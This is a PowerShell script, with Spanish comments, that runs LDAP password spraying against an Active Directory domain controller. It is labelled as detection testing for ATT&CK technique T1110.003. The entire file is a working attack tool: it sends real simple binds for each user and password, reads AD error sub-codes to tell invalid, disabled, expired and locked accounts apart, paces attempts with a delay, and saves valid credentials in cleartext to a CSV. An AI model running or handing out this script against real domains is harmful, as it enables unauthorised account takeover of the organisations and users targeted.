# D1n0 🦖
# Pre-OSCP | Creado con ayuda de IA

# LDAP-PasswordSpray.ps1
# Password spraying contra LDAP (simple bind) para validacion de deteccion T1110.003 (Atomic Red Team).
# Usa System.DirectoryServices.Protocols para lanzar binds reales contra el DC y parsear el
# codigo de error extendido de AD, que distingue password invalida / cuenta bloqueada / deshabilitada.

[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [string]$UserList,

    [Parameter(Mandatory = $true)]
    [string]$Domain,

    [Parameter(Mandatory = $true)]
    [string]$Target,

    [Parameter(Mandatory = $false)]
    [int]$Port = 389,

    [Parameter(Mandatory = $false)]
    [switch]$UseSSL,

    [Parameter(Mandatory = $false)]
    [string]$Password,

    [Parameter(Mandatory = $false)]
    [string]$PasswordList,

    [Parameter(Mandatory = $false)]
    [int]$DelaySeconds = 30,

    [Parameter(Mandatory = $false)]
    [string]$OutFile = "ldap-spray-results_$(Get-Date -Format 'yyyyMMdd_HHmmss').csv"
)

Add-Type -AssemblyName System.DirectoryServices.Protocols

if (-not $Password -and -not $PasswordList) {
    Write-Error "Indica -Password o -PasswordList"
    exit 1
}
if ($Password -and $PasswordList) {
    Write-Error "Usa -Password o -PasswordList, no ambos"
    exit 1
}
if (-not (Test-Path $UserList)) {
    Write-Error "No se encuentra el fichero de usuarios: $UserList"
    exit 1
}

$users = Get-Content -Path $UserList | Where-Object { $_.Trim() -ne "" }

if ($PasswordList) {
    if (-not (Test-Path $PasswordList)) {
        Write-Error "No se encuentra el fichero de passwords: $PasswordList"
        exit 1
    }
    $passwords = Get-Content -Path $PasswordList | Where-Object { $_.Trim() -ne "" }
} else {
    $passwords = @($Password)
}

$results = @()

# si se pide SSL y se deja el puerto por defecto, saltar a 636 (LDAPS)
$actualPort = if ($UseSSL -and $Port -eq 389) { 636 } else { $Port }

Write-Host "[*] Password spray LDAP contra ${Target}:${actualPort} ($($users.Count) usuarios x $($passwords.Count) password(s), delay ${DelaySeconds}s)"

foreach ($pass in $passwords) {
    foreach ($user in $users) {

        $samAccount = $user.Split('@')[0]
        $upn = "$samAccount@$Domain"
        $timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
        $status = "UNKNOWN"

        $ldapId = New-Object System.DirectoryServices.Protocols.LdapDirectoryIdentifier($Target, $actualPort)
        $connection = New-Object System.DirectoryServices.Protocols.LdapConnection($ldapId)
        $connection.SessionOptions.ProtocolVersion = 3
        if ($UseSSL) { $connection.SessionOptions.SecureSocketLayer = $true }
        # AuthType Basic fuerza un simple bind: el DC evalua la credencial directamente y
        # devuelve el codigo de subestado (data XXX) aunque el bind falle
        $connection.AuthType = [System.DirectoryServices.Protocols.AuthType]::Basic
        $cred = New-Object System.Net.NetworkCredential($upn, $pass)

        try {
            $connection.Bind($cred)
            $status = "VALID"
            Write-Host "[+] $upn : $pass -> VALIDO" -ForegroundColor Green
        }
        catch [System.DirectoryServices.Protocols.LdapException] {
            $msg = $_.Exception.Message
            # codigos de subestado de AD: 52e invalida, 533 deshabilitada, 701 expirada, 775 bloqueada
            if ($msg -match "data 775") {
                $status = "LOCKED_OUT"
                Write-Host "[!] $upn -> cuenta bloqueada" -ForegroundColor Yellow
            }
            elseif ($msg -match "data 533") {
                $status = "DISABLED"
                Write-Host "[!] $upn -> cuenta deshabilitada" -ForegroundColor Yellow
            }
            elseif ($msg -match "data 532|data 701") {
                $status = "PASSWORD_EXPIRED"
            }
            elseif ($msg -match "data 52e") {
                $status = "INVALID"
            }
            else {
                $status = "ERROR: $msg"
            }
        }
        catch {
            $status = "UNREACHABLE"
            Write-Host "[-] $Target inalcanzable, abortando ($($_.Exception.Message))" -ForegroundColor Red
        }
        finally {
            $connection.Dispose()
        }

        $results += [PSCustomObject]@{
            Timestamp = $timestamp
            Target    = $Target
            User      = $upn
            Password  = $pass
            Status    = $status
        }

        if ($status -eq "UNREACHABLE") {
            $results | Export-Csv -Path $OutFile -NoTypeInformation -Encoding UTF8
            exit 1
        }

        Start-Sleep -Seconds $DelaySeconds
    }
}

$results | Export-Csv -Path $OutFile -NoTypeInformation -Encoding UTF8
Write-Host "[*] Resultados guardados en $OutFile"
$valid = $results | Where-Object { $_.Status -eq "VALID" }
Write-Host "[*] Credenciales validas encontradas: $($valid.Count)"
